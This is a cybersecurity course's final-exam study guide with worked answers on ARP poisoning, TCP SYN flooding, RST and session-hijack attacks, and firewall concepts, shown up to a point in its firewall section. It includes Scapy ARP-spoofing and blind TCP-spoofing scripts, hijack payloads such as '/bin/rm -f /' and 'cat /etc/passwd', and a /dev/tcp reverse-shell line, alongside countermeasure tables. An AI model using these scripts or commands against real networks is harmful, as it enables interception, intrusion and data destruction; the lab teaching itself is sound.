# Final Exam Scope & Preparation Guide

This guide is the full study package for the **Final Examination**. It covers five topics:
MAC & ARP attacks, Firewalls, Buffer Overflow (Set-UID), Race Conditions, and TCP attacks.

For each topic you get three things:

1. A **lab overview**, what the lab sets up and what each task does.
2. The **core concepts** you are expected to know.
3. **Worked answers** to every question in the matching exam problem sheet in
   [`exam/problems/`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/exam/problems/).

Read the overview first, then the concepts, then work the problems with the answers covered.

---

## 1. Final Exam Core Syllabus Matrix

| Module / Topic | Lecture Slides | Practical Lab | Lab Guide | Official SEED Manual | Problem Sheet |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **MAC & ARP Cache Poisoning** | [`N02_MAC_ARP.pptx`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lectures/N02_MAC_ARP.pptx) | [`lab/Web_ARP_Attack/`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/) | [ARP Guide](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/ARP_Attack_Step_By_Step_Guide.md) | [Web_ARP_Attack.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/Web_ARP_Attack.pdf) | [MAC_ARP_ex.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/exam/problems/MAC_ARP_ex.pdf) |
| **TCP Protocol Attacks** | [`N06_TCP.pptx`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lectures/N06_TCP.pptx) | [`lab/TCP_Attacks/`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/TCP_Attacks/) | [TCP Guide](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/TCP_Attacks/TCP_Attacks_Step_By_Step_Guide.md) | [TCP_Attacks.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/TCP_Attacks.pdf) | [TCP_Attacks_ex.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/exam/problems/TCP_Attacks_ex.pdf) |
| **Linux Firewalls & Netfilter** | [`N07_Firewalls.pptx`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lectures/N07_Firewalls.pptx) | [`lab/Firewall/`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Firewall/) | [Firewall Guide](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Firewall/Firewall_Step_By_Step_Guide.md) | [Web_Firewall.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/Web_Firewall.pdf) | [Firewall_ex.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/exam/problems/Firewall_ex.pdf) |
| **Buffer Overflow (Set-UID)** | [`S04_Buffer_Overflow.pptx`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lectures/S04_Buffer_Overflow.pptx) | [`lab/buffer-overflow-setuid-lab/`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/buffer-overflow-setuid-lab/) | [BOF Guide](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/buffer-overflow-setuid-lab/README.md) | [SW_Buffer_Overflow_Setuid.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/SW_Buffer_Overflow_Setuid.pdf) | [Buffer_Overflow_ex.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/exam/problems/Buffer_Overflow_ex.pdf) |
| **Race Conditions & TOCTOU** | [`S07_Race_Condition.pptx`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lectures/S07_Race_Condition.pptx) | [`lab/race-condition-lab/`](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/race-condition-lab/) | [Race Guide](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/race-condition-lab/README.md) | [SW_Race_Condition.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/SW_Race_Condition.pdf) | [Race_Condition_ex.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/exam/problems/Race_Condition_ex.pdf) |

The one idea linking these topics: **a system trusts input it should have checked**, ARP trusts any reply, TCP trusts spoofable sequence numbers, `strcpy` trusts the string length, and the race-condition program trusts that a file has not changed between the check and the use.

---

# PART A: MAC & ARP ATTACKS

## A.0 Lab Overview

The ARP lab uses three containers on one LAN (`10.9.0.0/24`): victims **A** and **B**, and attacker **M**. All three see each other's broadcast traffic.

- **Task 1, ARP cache poisoning.** From M, write a wrong IP→MAC mapping into A's ARP cache, using three methods: 1.A a spoofed ARP **request**, 1.B a spoofed ARP **reply**, 1.C a **gratuitous** ARP. Check the result with `arp -n` on A.
- **Task 2, MITM on Telnet.** Poison both A and B so each thinks M's MAC owns the other's IP. Turn on IP forwarding to pass traffic, then sniff and modify the Telnet stream.
- **Task 3, MITM on Netcat.** Same idea against a netcat session instead of Telnet.

Key tools: Scapy for crafting ARP/Ethernet frames, `arp -n` to read a cache, `sysctl net.ipv4.ip_forward` to toggle forwarding.

## A.1 Learn the Concepts (plain words)

**Two addresses, two layers.** Every machine on a LAN has two addresses. The **IP address** is what apps and routing use. The **MAC address** is burned into the network card and is what actually delivers a frame on the wire. On the local wire, delivery is by MAC, not IP, so before a host can send, it must know the MAC that owns the IP it wants.

**The wire is a shared room.** Ethernet is a broadcast medium: every frame physically reaches every card on the segment. Normally a card keeps only frames addressed to its own MAC (or to broadcast) and drops the rest. **Promiscuous mode** switches off that filter, so the card keeps every frame it hears. That is how sniffing works.

**ARP is the translator.** When a host has an IP but needs the MAC, it shouts to the whole LAN: "who has 10.9.0.6?", a broadcast **request**. The owner answers "that's me, here is my MAC", a **reply**. Now the sender can build the frame. To avoid asking every time, each host remembers answers in an **ARP cache** for a while.

**Where the flaw lives.** A host trusts *any* ARP message it hears and updates its cache from it, even a reply it never asked for. No signature, no check of who sent it. So an attacker just announces a false IP→MAC pair and the victim believes it. That single missing check is the whole vulnerability.

**Three ways to lie.** Spoofed **request** (`op=1`), spoofed **reply** (`op=2`), or a **gratuitous** ARP (an unsolicited "here I am" broadcast). Which one actually sticks in the cache depends on the OS, so the lab tries all three. Each puts the attacker's MAC behind someone else's IP.

**Man-in-the-middle = lie to both sides.** Poison A so B's IP maps to M's MAC, and poison B so A's IP maps to M's MAC. Now both send to M. For A and B to keep talking, M has to pass the packets along: turn **IP forwarding on** and the kernel relays them automatically (M only watches). Turn forwarding **off** and M relays by hand from the attack script, which is exactly what lets M **change** a packet before sending it on. With no relay at all, the conversation just dies (a denial of service, not a MITM).

**Why ARP attacks are LAN-only.** ARP frames are link-layer and routers do not forward them. The attacker must already be on the victim's segment. A story about "remote ARP poisoning from across the Internet" is nonsense: those frames would never arrive.

Quick recap: ARP maps IP→MAC by broadcast; hosts cache any reply without checking (the flaw); poison via request/reply/gratuitous; MITM needs both sides poisoned plus a relay (forwarding on = observe, forwarding off + manual relay = modify); only works on the local segment.

### A.1.1 The attacker's opening → how the defense closes it

| The opening (attacker's chance) | How the attacker uses it | How the countermeasure removes the chance |
| :--- | :--- | :--- |
| ARP accepts any reply, unchecked | Announce a false IP→MAC; victim caches it | **Static ARP entries** for key hosts (gateway), a hardcoded mapping can't be overwritten |
| The LAN trusts whoever is on it | Attacker plugs into the same segment and poisons at will | **Switch defenses**: Dynamic ARP Inspection (DAI), port security, 802.1X, an unauthorized device never gets a foothold |
| Traffic flows in the clear once intercepted | Read and alter the relayed packets | **Encryption (TLS/SSH)**: the MITM still relays, but sees and changes nothing useful |
| Caches expire, so one lie fades | Re-poison on a timer to keep the false entry alive | A **static entry** has no expiry to exploit; monitoring tools flag the repeated spoof |

The theme: the attack exists because ARP trusts without checking, so every real defense either **adds the missing check** (static/DAI) or **makes a successful intercept worthless** (encryption).

### A.1.2 Picture it

```
NORMAL                          AFTER POISONING (MITM)
A ----------> B                 A ---> [ M ] ---> B
B ----------> A                 B ---> [ M ] ---> A

A's cache:  B_IP -> B_MAC        A's cache:  B_IP -> M_MAC   (lie)
B's cache:  A_IP -> A_MAC        B's cache:  A_IP -> M_MAC   (lie)

How M relays what it intercepts:
  IP forwarding ON            -> kernel passes packets, M only WATCHES
  IP forwarding OFF + script  -> M passes by hand, can MODIFY
  no relay at all             -> traffic dies (DoS, not MITM)

The one forged message that does it:
  Attacker -> A:  "B_IP is at M_MAC"   (reply op=2 / request op=1 / gratuitous)
  A believes it. No question asked. That missing check is the whole bug.
```

## A.2 Problem Sheet: Worked Answers (`MAC_ARP_ex.pdf`)

**N2.1, What is promiscuous mode for?** It makes the network card hand every frame it sees to the OS, not just frames addressed to its own MAC or to broadcast. It is needed for sniffing all LAN traffic.

**N2.2, How can MAC addresses track users?** A MAC address is globally unique and tied to the device. As a laptop or phone joins different Wi-Fi networks, the same MAC appears, so it can be used to follow the device across locations. (Modern OSes fight this with MAC randomization.)

**N2.3, Why is loopback called "loopback"?** Traffic sent to it never reaches a physical wire; the stack loops it straight back to the same host (`127.0.0.1`). It is for a host talking to itself.

**N2.4, Loopback vs dummy interface.** Both are virtual and carry no traffic to a real wire. Loopback (`lo`, `127.0.0.1`) always loops a packet back to the local host. A **dummy** interface is a configurable virtual NIC you can assign arbitrary addresses to and route through, used for testing and to host stable addresses; it discards anything actually transmitted.

**N2.5, Why do we need ARP?** Ethernet delivers frames by **MAC** address, but applications and IP routing work with **IP** addresses. ARP bridges the two by finding the MAC that currently owns a given IP on the local link.

**N2.6, `10.9.0.5` pings `10.9.0.6`; Ethernet header of the ARP request.** (1) Destination MAC = `ff:ff:ff:ff:ff:ff` (broadcast, nobody yet knows who owns `.6`). (2) Source MAC = the sender's own NIC MAC (`10.9.0.5`'s MAC).

**N2.7, Same ping; ARP message fields.** (1) Sender's MAC = `10.9.0.5`'s MAC. (2) Sender's IP = `10.9.0.5`. (3) Target MAC = `00:00:00:00:00:00` (unknown, this is what we are asking for). (4) Target IP = `10.9.0.6`.

**N2.8, `10.9.0.0/24` host pings `93.184.216.34` (off-LAN); target IP of the ARP request?** `10.9.0.1`, the **default router**. The destination is off the subnet, so the host ARPs for the gateway's MAC, not the remote host's.

**N2.9, `10.9.0.5` pings `10.9.0.100` (does not exist on LAN); can another LAN machine sniff the ping?** No ping ever leaves. The host first ARPs for `10.9.0.100`, gets no reply, so the ICMP echo is never sent. A sniffer only sees the unanswered ARP requests.

**N2.10, `10.9.0.5` pings `1.2.3.4` (off-Internet, non-existent); can a LAN machine sniff it?** Yes. `1.2.3.4` is off-subnet, so the host sends the ping to its default router's MAC. That frame goes onto the LAN and a sniffer in promiscuous mode captures it, even though the destination is unreachable.

**N2.11, Spoof an ARP request to poison `10.9.0.5`'s cache.** Send a request whose sender fields carry the IP you want to impersonate but **your** MAC. The target caches the sender pair:
```python
from scapy.all import *
victim_ip = "10.9.0.5"
spoof_ip  = "10.9.0.1"          # the IP we impersonate (e.g. the gateway)
E = Ether(dst="ff:ff:ff:ff:ff:ff")          # broadcast
A = ARP(op=1, psrc=spoof_ip, hwsrc=ATTACKER_MAC, pdst=victim_ip)
sendp(E/A)
```

**N2.12, Spoof an ARP reply to poison `10.9.0.5`.** Same mapping, sent as a reply (`op=2`) straight to the victim:
```python
E = Ether(dst=VICTIM_MAC)
A = ARP(op=2, psrc=spoof_ip, hwsrc=ATTACKER_MAC, pdst=victim_ip, hwdst=VICTIM_MAC)
sendp(E/A)
```

**N2.13, Spoof a gratuitous ARP to poison `10.9.0.5`.** A gratuitous ARP announces a mapping to everyone; `psrc` and `pdst` are the spoofed IP, destination is broadcast:
```python
E = Ether(dst="ff:ff:ff:ff:ff:ff")
A = ARP(op=2, psrc=spoof_ip, hwsrc=ATTACKER_MAC, pdst=spoof_ip,
        hwdst="ff:ff:ff:ff:ff:ff")
sendp(E/A)
```

**N2.14, Can we poison ARP from a remote computer?** No. ARP frames are link-layer broadcasts that routers do not forward. The attacker must be on the same LAN segment as the victim.

**N2.15, News: outsiders sent spoofed ARP from remote machines. Fake or real?** Almost certainly fake/garbled. ARP cache poisoning cannot be launched remotely across the Internet, the packets would never reach the target's LAN. A remote attacker would first have to compromise a machine already inside that LAN.

**N2.16, MITM: what must M do to modify A→B packets?** Poison **both** A (so B's IP maps to M's MAC) and B (so A's IP maps to M's MAC), enable IP forwarding, intercept each A→B packet, alter it, fix the checksums, and forward it to B. M must keep re-poisoning because caches expire.

**N2.17, MITM and IP forwarding.** (1) Forwarding **off**: M receives the redirected packets but drops them, the connection stalls (a DoS). (2) Forwarding **on**: the kernel silently relays them to the real destination, so A and B keep talking and M only observes. (3) To **modify**, the attacker turns forwarding **off** and relays packets manually from the attack script, otherwise the kernel would forward the original before the script can change it.

**N2.18, How does M get the A→B packet?** Because M poisoned A, A's frames for B are addressed to M's MAC at the link layer and delivered to M.

**N2.19, Why delete the IP and TCP checksums before resending?** The checksums were correct for the original packet. After editing the payload they are stale. Deleting them makes Scapy recompute valid checksums; otherwise the receiver rejects the packet as corrupt.

**N2.20, In the sniff filter, can we use A's IP instead of A's MAC?** Better to use A's MAC. After poisoning, frames from A still carry A's source MAC, so a MAC filter reliably catches them. An IP filter can also match the attacker's own forwarded copies and cause loops/duplication; the MAC filter is precise to the link.

**N2.21, Complete the spoofed-request MITM code.** Goal: tell A that B's IP is at M's MAC, and tell B that A's IP is at M's MAC.
```python
# Spoofed ARP request to Host A  -> poison A so B's IP maps to M's MAC
ether1 = Ether(dst = "aa:bb:cc:dd:ee:05")   # A's MAC
arp1 = ARP(op=1)
arp1.psrc  = "10.9.0.6"                      # B's IP (spoofed)
arp1.hwsrc = "aa:bb:cc:dd:ee:09"             # M's MAC
arp1.pdst  = "10.9.0.5"                       # A's IP
sendp(ether1/arp1)

# Spoofed ARP request to Host B  -> poison B so A's IP maps to M's MAC
ether2 = Ether(dst = "aa:bb:cc:dd:ee:06")   # B's MAC
arp2 = ARP(op=1)
arp2.psrc  = "10.9.0.5"                       # A's IP (spoofed)
arp2.hwsrc = "aa:bb:cc:dd:ee:09"             # M's MAC
arp2.pdst  = "10.9.0.6"                       # B's IP
sendp(ether2/arp2)
```

---

# PART B: TCP ATTACKS

## B.0 Lab Overview

The TCP lab uses victims and an attacker on one LAN plus an internal server.

- **Task 1, SYN flooding.** Flood a listening port with spoofed SYNs to fill the half-open (SYN-RECV) queue so real clients cannot connect. 1.1 in Python (slow), 1.2 in C (fast enough to win), 1.3 re-run with the **SYN cookie** countermeasure on to see it defeat the attack.
- **Task 2, TCP RST attack.** Spoof a RST packet into an established Telnet session to tear it down. Needs correct source/dest IP and port plus a sequence number inside the window.
- **Task 3, Session hijacking.** Inject a command into a live Telnet session by spoofing a data segment with the right sequence/ack numbers.
- **Task 4, Reverse shell.** Use the hijack to run a reverse-shell command so the server connects back to the attacker.

Key facts: queue size is `net.ipv4.tcp_max_syn_backlog`; `netstat -nat` shows SYN-RECV entries; SYN cookies are `net.ipv4.tcp_syncookies`.

**Why even the C flood often fails on the first try.** Three things keep the queue from filling: (1) the server **retransmits** SYN+ACKs and keeps half-open entries alive, so slots don't free up the way you expect; (2) the real backlog is **larger than the number you set**, the kernel rounds `tcp_max_syn_backlog` up (you may ask for 128 and get ~512); and (3) the **TCP metrics cache** reserves most of the queue (on the order of 60 of 80 slots) for clients the server has seen before, leaving only a few for your spoofed SYNs. Clear that cache with `ip tcp_metrics flush`, then re-run and measure. The lesson: the queue you are fighting is bigger and better defended than the raw `tcp_max_syn_backlog` value suggests.

## B.1 Learn the Concepts (plain words)

**TCP is a reliable byte stream over unreliable IP.** IP just throws packets and hopes. TCP adds order and reliability on top. Every byte in the stream is numbered with a **sequence number**. The receiver replies with an **acknowledgment number** meaning "I have everything up to here, send that next". Anything lost is resent. This numbering is the heart of every TCP attack: forge the right numbers and the receiver believes you.

**No message boundaries.** TCP is a stream of bytes, not of messages. Two `send` calls may arrive glued together or split apart, so the app must add its own framing (a length or a delimiter) if it needs to know where each piece ends. UDP is the opposite: one `send` is one datagram kept whole, but with no order and no reliability.

**The handshake, and why it costs the server.** Opening a connection takes three steps: client → **SYN**, server → **SYN+ACK**, client → **ACK**. The moment the server sends SYN+ACK it has a half-finished connection, so it saves a small record in a fixed-size **half-open (SYN) queue** and waits for the final ACK.

**SYN flooding.** The attacker sends a storm of SYNs with **fake source IPs** and never sends the final ACK. Each one takes a slot in that small queue. When the queue fills, real clients can't get in. The fake IPs matter: if a spoofed IP belonged to a real machine, that machine would get an unexpected SYN+ACK and answer with a **RST**, which frees the slot and weakens the attack. Note what the attack does *not* do, the server stays up, existing connections keep working, and only new connections to that one port fail.

**SYN cookies, the fix.** Stop storing half-open state at all. The server encodes the connection details into the sequence number it sends in SYN+ACK, then rebuilds everything from the number in the client's returning ACK. Nothing is stored, so there is nothing to exhaust. It is switched on under attack.

**Reset attack.** A **RST** packet means "this connection is dead, drop it now". If the attacker forges a RST carrying the right IPs, the right ports, and a sequence number **inside the current window**, both ends tear the connection down. On a LAN the attacker sniffs those numbers; from outside they must be guessed, which is the hard part. Encryption does not save you, SSH encrypts the payload, but the TCP header (RST flag, sequence number) is in the clear, so a forged RST still kills the session.

**Session hijacking.** Instead of killing the connection, inject your own data into it. Spoof a segment that looks like it came from the client, carrying the **exact sequence number the server expects next**, with a command as the payload. The server treats it as the real user's typing and runs it. The sequence number must be exact; the ack is only loosely checked. If the sequence is off (say +100), the server files the segment as out-of-order, never fills the gap, and never runs it. SSH defeats hijacking: injected bytes fail its integrity check and are thrown away.

**Reverse shell.** The injected command tells the server to open a shell wired back to the attacker, `/bin/bash -i > /dev/tcp/<ip>/<port> 0<&1 2>&1`, so the attacker types commands into their own listener and the server runs them.

**Mitnick attack (blind spoofing).** Used when the attacker cannot see the replies. B trusts A. The attacker first **silences A** (SYN-flood it) so A cannot send a RST, then spoofs a SYN from A to B. B's SYN+ACK goes to the muted A. Because B's initial sequence numbers were **predictable**, the attacker guesses the number and sends the final ACK as A, completing a handshake it never actually saw. The modern defense is **randomizing initial sequence numbers**, which makes the guess impractical.

Quick recap: everything rides on sequence/ack numbers; SYN flood fills the small half-open queue with spoofed SYNs; SYN cookies remove the stored state; RST needs a sequence in-window and still works against SSH; hijacking needs the exact next sequence number and is stopped by SSH; Mitnick = mute the trusted host + guess a predictable ISN.

### B.1.1 The attacker's opening → how the defense closes it

| The opening (attacker's chance) | How the attacker uses it | How the countermeasure removes the chance |
| :--- | :--- | :--- |
| Half-open queue is small and holds state | Flood spoofed SYNs until the queue is full | **SYN cookies**: store no half-open state, rebuild from the ACK, nothing left to fill |
| Source IP can be forged (raw sockets) | Use random/dead source IPs so entries never clear | **Ingress filtering** drops packets with impossible source IPs; **SYNPROXY** on the firewall absorbs SYNs before the server |
| On a LAN, seq/ack numbers are visible | Sniff them, then forge an in-window RST or data segment | Put the attacker **off-path** (switched/encrypted network) so the numbers can't be read |
| Initial sequence numbers are predictable | Guess the ISN and spoof blind (RST or Mitnick) | **Randomize the ISN**: a correct blind guess becomes impractical |
| Injected bytes are accepted on trust | Hijack the session and run a command | **Encryption (SSH/TLS)**: injected bytes fail the integrity check and are discarded |

The theme: flooding is beaten by **holding no state** and **filtering spoofed packets**; injection and blind spoofing are beaten by making the needed numbers **unknowable** (randomized, off-path) and making stray bytes **unusable** (integrity checks). Note the gap: a forged **RST still kills an SSH session**, because the header is in the clear.

### B.1.2 Picture it

```
Three-way handshake (what a real connection costs):
  Client                                 Server
    | ---- SYN  seq=x -----------------> |
    | <--- SYN-ACK  seq=y, ack=x+1 ----- |   server now half-open (SYN queue)
    | ---- ACK  ack=y+1 --------------> |
    |========== connection ESTABLISHED ===|

SYN flooding (fill the half-open queue):
  Attacker (spoofed src IPs) == SYN ==> Server
       (never sends final ACK)             SYN queue fills
                                           -> real clients refused
  Fix: SYN cookies (server keeps no state until the real ACK returns)

Injection (RST / hijack) only works if the numbers line up:
  spoof  src=A --> B   with seq = the next byte B expects (in-window)
       -> B accepts it as if it came from A
```

## B.2 Problem Sheet: Worked Answers (`TCP_Attacks_ex.pdf`)

**N6.1, Client program.** (1) The OS assigns an **ephemeral source port** automatically on `connect()`, so the client does not set one explicitly; replies come back to that port. (2) `tcp.connect(...)` triggers the three-way handshake. (3) Not necessarily, TCP is a byte stream, so the two `sendall()` calls may be merged into one segment (Nagle) or split differently; message boundaries are not preserved.

**N6.2, Server program.** (1) `listen()` does **not** block; it marks the socket passive and returns at once. (2) `accept()` blocks until a client connects and returns a new connected socket. (3) The new socket represents one specific client connection; the original listening socket must stay free to accept further connections, so it cannot double as the data socket.

**N6.3, Two clients to one server.** (1) **TCP**: not mixed. Each connection is a separate socket identified by the 4-tuple (src IP, src port, dst IP, dst port); the server reads each stream independently. (2) **UDP**: they can interleave. A single UDP server socket receives datagrams from both clients; the server must read the sender address on each `recvfrom` to tell them apart.

**N6.4, Message boundaries.** (1) **UDP** preserves boundaries: one `send` = one datagram = one `recv`, so each piece arrives whole. (2) **TCP** is a byte stream with no boundaries; the application must add its own framing (length prefix or delimiter) to know where each piece ends.

**N6.5, Does SYN flooding freeze the server?** No. The machine keeps running and existing connections continue. Only **new** connections to the attacked port fail, because its half-open queue is full.

**N6.6, Why randomize the source IP?** Two reasons. If a real host owned the spoofed IP, it would receive the unexpected SYN+ACK and send a **RST**, which clears the half-open entry and undoes the attack. Random (often non-existent) IPs leave the entries to sit until they time out, and they spread the fake connections so they are harder to filter.

**N6.7, If the spoofed IP belongs to a live machine?** That machine gets a SYN+ACK it never asked for and replies with a RST. The RST frees the half-open slot on the victim, weakening the attack. So using live-host addresses is counterproductive.

**N6.8, Attack targets port 23 only; can users still telnet to port 8023?** Yes. The half-open queue is per listening socket (per port). Flooding port 23 fills only its queue; port 8023 has its own queue and stays usable.

**N6.9, SYN flooding without root?** No (for the usual method). Spoofing arbitrary source IP addresses requires crafting raw packets, which needs root (raw-socket privilege). Without it you cannot forge the source address.

**N6.10, Why fill the half-open queue instead of the full-connection memory?** The half-open queue is **small and bounded** (e.g. 128), so a handful of spoofed SYNs fills it, and each SYN costs the attacker almost nothing while forcing the server to hold state. Exhausting full-connection memory would require completing real handshakes, which needs real IPs and far more traffic.

**N6.11, Fixed SYN+ACK sequence number → a different DoS.** If the server's initial sequence number is predictable (fixed), an attacker can **forge the final ACK** without ever seeing the SYN+ACK. Send a SYN with a spoofed non-existent source, then send the matching ACK (you know the server's ISN), completing many **full** connections to machines that do not exist. These sit in the established table consuming memory until they time out.

**N6.12, "Drop the half-open buffer, the attack dies." Agree?** This is essentially what **SYN cookies** do, and yes it defeats classic SYN flooding, the server stores no per-SYN state and rebuilds the connection from the client's ACK. The trade-off: some TCP options cannot be carried, so it is used only under attack, not always.

**N6.13, Resetting a connection between two remote machines (can't see the packets), the challenge?** You cannot sniff the sequence numbers, ports, or window. To inject a valid RST you must **guess** the exact ports and a sequence number inside the current window, a huge search space, which is why remote RST attacks are hard without predictable parameters.

**N6.14, Are RST attacks effective against SSH?** Yes, at the TCP layer. SSH encrypts the payload but the TCP header (including the RST flag and sequence number) is plaintext. A valid RST still tears the connection down. (It cannot be used to inject meaningful data, only to kill the session.)

**N6.15, Is UDP subject to reset attacks?** No. UDP is connectionless, there is no connection state and no RST mechanism, so there is nothing to reset.

**N6.16, Build a hijacking packet (server has acknowledged seq 1000, client has acknowledged seq 3000).** To run a command on the server, spoof a segment **from client to server**:
- Source IP / Dest IP: `10.0.2.5` (client) → `10.0.2.9` (server).
- Source port / Dest port: the client's port → `23` (Telnet).
- **Sequence number = 1000.** The server acknowledged the client's data up to 1000, so 1000 is the next client byte it expects, the injected data must carry that number to be accepted.
- **Ack number = 3000.** The client had acknowledged the server up to 3000, so that is the next server byte; set the ACK flag with this value.
- TCP data: the command to run, e.g. `"\r cat /etc/passwd\r"`.

**N6.17, Hijack uses X+100 instead of X.** The segment lands **ahead** of what the server expects. The server buffers it as out-of-order data and does not deliver it yet; the 100-byte gap is never filled, so the command is never processed. The attack fails (or at best stalls). The sequence number must match the expected value.

**N6.18, Hijack an SSH connection?** No. You can inject TCP segments, but SSH integrity-protects the stream. Injected bytes fail the MAC check and are discarded (and usually tear the session down). You cannot inject a working command.

**N6.19, Hijack a telnet session to run `/bin/rm -f /` (ack digits corrupted as `**`).** The ack number does not matter for what the server accepts, only the **sequence** number must be right. Spoof:
- Src IP `10.9.0.7`, Dst IP `10.9.0.6` (direction server→client here; to inject into the server set src=client, dst=server). Use the captured 4-tuple, swapping direction to send toward the server.
- Source Port `23`, Dest Port `45634` as captured (swap for the server-bound packet).
- **Sequence number = 2737422009** (the captured next-expected value, this is what must be exact).
- Ack number: any plausible value; the corrupted `**` digits are irrelevant because the receiver checks the sequence number against its window, not the exact ack. Set the ACK flag with a reasonable number.
- TCP data: `"\r /bin/rm -f /\r"`.

Brief reasoning: the receiver accepts data whose sequence number matches what it expects; the ack is only loosely checked, so the two unknown digits do not block the attack.

**N6.20, Mitnick attack with A offline; how does Mitnick get B to connect "from A"?** B trusts A. Mitnick spoofs a SYN from A's IP to B. B replies SYN+ACK **to A**, but A is down (and he first silently disables A, e.g. by SYN-flooding it, so A cannot send a RST). Because B's initial sequence numbers were **predictable**, Mitnick guesses the ISN and sends the final ACK spoofed from A, completing the handshake without ever seeing B's SYN+ACK. He then rides this connection into the trusted login.

**N6.21, Why can UDP be used for amplification but not TCP?** UDP is connectionless and spoofable: one small spoofed request makes the server send a large reply to the victim, with no handshake. TCP requires the three-way handshake to complete before data flows, and the handshake's SYN+ACK goes to the spoofed victim, not the attacker, so the attacker cannot drive the large response. No amplification.

**N6.22, Python SYN flood too slow + many RSTs coming back.** Python sends only a few packets per second, so the victim's queue drains (entries time out or are cleared) faster than it fills. The returning **RSTs**, triggered because the spoofed IPs or the NAT send resets, remove half-open entries, so the slow Python attacker can never keep the queue full. C is fast enough to outpace the clearing.

**N6.23, Blind spoofing past a firewall (only B at `192.168.60.5` may reach server A at `10.9.0.5`; A's ISN is fixed `0x1000`; B is offline).** Spoof the whole handshake as B, using the known fixed ISN:
```python
from scapy.all import *
A_ip = "10.9.0.5"; B_ip = "192.168.60.5"; port = 9090
# 1) SYN as B
send(IP(src=B_ip, dst=A_ip)/TCP(sport=33333, dport=port, flags="S", seq=1000))
# A replies SYN+ACK to B with ISN = 0x1000 (we never see it; B is offline so no RST)
# 2) Final ACK: ack = A's ISN + 1
send(IP(src=B_ip, dst=A_ip)/TCP(sport=33333, dport=port, flags="A",
                                 seq=1001, ack=0x1001))
# 3) Send data on the now-established connection
send(IP(src=B_ip, dst=A_ip)/TCP(sport=33333, dport=port, flags="A",
                                 seq=1001, ack=0x1001)/"malicious message\n")
```
It works because A's ISN is predictable (`0x1000`), so we can forge the ACK blind, and B being offline means no RST undoes the forged connection.

---

# PART C: FIREWALLS

## C.0 Lab Overview

The firewall lab has an internal network `192.168.60.0/24`, an external network `10.9.0.0/24`, and a **router** between them with two interfaces: `eth0 = 10.9.0.11` (external) and `eth1 = 192.168.60.11` (internal).

- **Task 1, Kernel-module firewall.** 1.A build and load a bare loadable kernel module (LKM). 1.B register a **Netfilter hook** that inspects packets and drops chosen ones (e.g. block HTTP to a host).
- **Task 2, Stateless `iptables`.** 2.A protect the router (INPUT/OUTPUT), 2.B protect the internal network via the FORWARD chain and ICMP rules, 2.C protect internal servers (allow outside access only to the telnet server on `192.168.60.5`).
- **Task 3, Stateful firewall.** 3.A watch `conntrack -L` for TCP/UDP/ICMP, 3.B rewrite Task 2.C rules with `-m conntrack --ctstate ESTABLISHED,RELATED`.
- **Task 4, Rate limiting** with the `limit` module. **Task 5, Load balancing** with the `statistic` module (`nth` / `random`).

## C.1 Learn the Concepts (plain words)

**What a firewall decides.** A firewall sits where traffic crosses a boundary and makes one decision per packet: allow or drop. Traffic coming in is **ingress**, going out is **egress**. There are three kinds: a **packet filter** judges each packet on its own, a **stateful firewall** remembers whole connections, and a **proxy** understands the application and speaks it on your behalf.

**Netfilter is the hook system inside the kernel.** The Linux network stack has five fixed points, **hooks**, where your code can look at a packet and return a decision. **iptables** is just the user-space tool that installs rules into this machinery; the real filtering happens in the kernel. (That is why Task 1 loads a small **kernel module**: a normal program can't register a hook, so you load code that can.)

**The five hooks follow a packet's journey.** `PRE_ROUTING` (just arrived, before the routing decision) → then the stack decides where it's going. For this host: `LOCAL_IN`. Passing through to another host: `FORWARD`. Made by this host: `LOCAL_OUT`. And `POST_ROUTING` right before it leaves. So which hooks a packet meets depends on its path:
- **To me** → PRE_ROUTING, LOCAL_IN
- **Through me** (router) → PRE_ROUTING, FORWARD, POST_ROUTING
- **From me** → LOCAL_OUT, POST_ROUTING

**Verdicts and order.** A hook function returns a verdict: `NF_ACCEPT` (pass to the next check), `NF_DROP` (discard now), plus a few others. The trap: `NF_ACCEPT` does **not** mean "allowed for good", it means this function is done with it, and a later hook can still drop it. When several functions sit on one hook they run in **priority order, lowest number first**, and a `NF_DROP` stops the rest.

